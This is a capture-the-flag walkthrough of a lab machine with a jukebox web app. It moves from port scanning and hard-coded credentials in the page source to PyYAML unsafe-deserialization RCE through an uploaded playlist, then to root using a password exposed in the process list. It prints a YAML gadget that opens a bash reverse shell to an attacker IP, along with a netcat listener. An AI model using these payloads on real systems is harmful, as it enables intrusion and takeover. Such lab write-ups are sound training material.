**Beach Bar**

At the Beach Bar, even shell access is complimentary. The jukebox takes
requests. Any kind.

<img src="./assets/media/image1.png"
style="width:5.44868in;height:4.44854in" />

<img src="./assets/media/image2.png"
style="width:5.50077in;height:1.73983in" />

The first step in this CTf is to find the open ports, which I did using
Nmap

Nmap -sCV IP_ADRESS

<img src="./assets/media/image3.png"
style="width:5.184in;height:3.20367in" />

Ports found:

1.  22 SSh

2.  80 http gunicorn

There are no special ports here, but it does show i can just open the
web page and it should work.

The next step, because it’s a web site, i wanted to find any hidden
directories. I found one which was open to the public and a few which
were behind a login page probably.

<img src="./assets/media/image4.png"
style="width:5.02873in;height:2.95394in" />

I open the web app, and it immediately opened the login page, so it does
work and the landing page is the login page.

To find credentials the first thing I wanted to do it to try my luck
with hard coded credentials. I opened the code source.

<img src="./assets/media/image5.png"
style="width:6.26806in;height:3.74444in" />

While going over the page I spotted a massage that was left here by the
developers. It had a username and password, great.

This is clearly a problematic thing to do:

1.  Never hard code credentials

2.  Never use credentials which are very short and same for username and
    password. It would have been very to brute force this if we tried.

<img src="./assets/media/image6.png"
style="width:6.26806in;height:2.22292in" />

Upon logging in , I saw that there are a few options:

1.  Floor – main page

2.  Import – for placing a song list for the music box

3.  Export – getting a yaml music play list.

<img src="./assets/media/image7.png"
style="width:6.26806in;height:0.56458in" />

Once you upload the list, you can see that it loaded it to the server
without checking or requiring validation off who I was.

<img src="./assets/media/image8.png"
style="width:6.26806in;height:5.65347in" />

Because the list was YAML, I was looked online to see what I could find.
And I saw a vulnerability that might help.

The YAML tag **!!python/object/apply:subprocess.check_output** is a
classic insecure deserialization gadget in Python's PyYAML library that
achieves **Remote Code Execution (RCE)** when untrusted YAML is parsed
with an unsafe loader.

To test it, I simply tried to get some information. And it worked. There
is one more vuln to consider in the list. I wasn’t validated, the format
wasn’t validated and content wasn’t validated. Triple threat found.

<img src="./assets/media/image9.png"
style="width:6.26806in;height:5.83542in" />

The next step was to create a revshell and see what I get, i used this
shell:

!!python/object/apply:os.system

\["bash -c 'bash -i \>& /dey/tcp/10.145.102.155/4444 0\>&1'"\]

I opened a listener on my system:

Nc -lvnp 4444

And there is an open shell on the system:

<img src="./assets/media/image10.png"
style="width:6.26806in;height:3.98056in" />

After looking around for a minute, I was able to find the user flag 😊

<img src="./assets/media/image11.png"
style="width:6.26806in;height:1.76944in" />

The next step was to find the root flag, for that I needed a privilege
escalation plan.

I wanted to get a more stable shell, it did take a few attempts to get
it right abut it worked.

Python3 -c ‘import pty;pty.spawn(“/bin/bash”)’

<img src="./assets/media/image12.png"
style="width:6.26806in;height:0.70556in" />

After that I pressed: ctrl +z to move the shell to the background and
then typed:

stty raw -echo

Even though you can’t see it I typed fg (foreground) to get the shell
back.

<img src="./assets/media/image13.png"
style="width:6.26806in;height:1.79375in" />

After I got back a stable shell, I started looking process on the
system. But there were a lot of then, so I knew there was clue about
jukebox, so I narrowed down the search for that name and found something
interesting. There was yet another exposed password.

Password: SunsetSpritz2024!

<img src="./assets/media/image14.png"
style="width:6.26806in;height:0.64375in" />

I tried it to switch to the root user, and it worked.

<img src="./assets/media/image15.png"
style="width:5.26115in;height:1.14599in" />

There is the root flag 😊

<img src="./assets/media/image16.png"
style="width:6.21962in;height:0.69801in" />
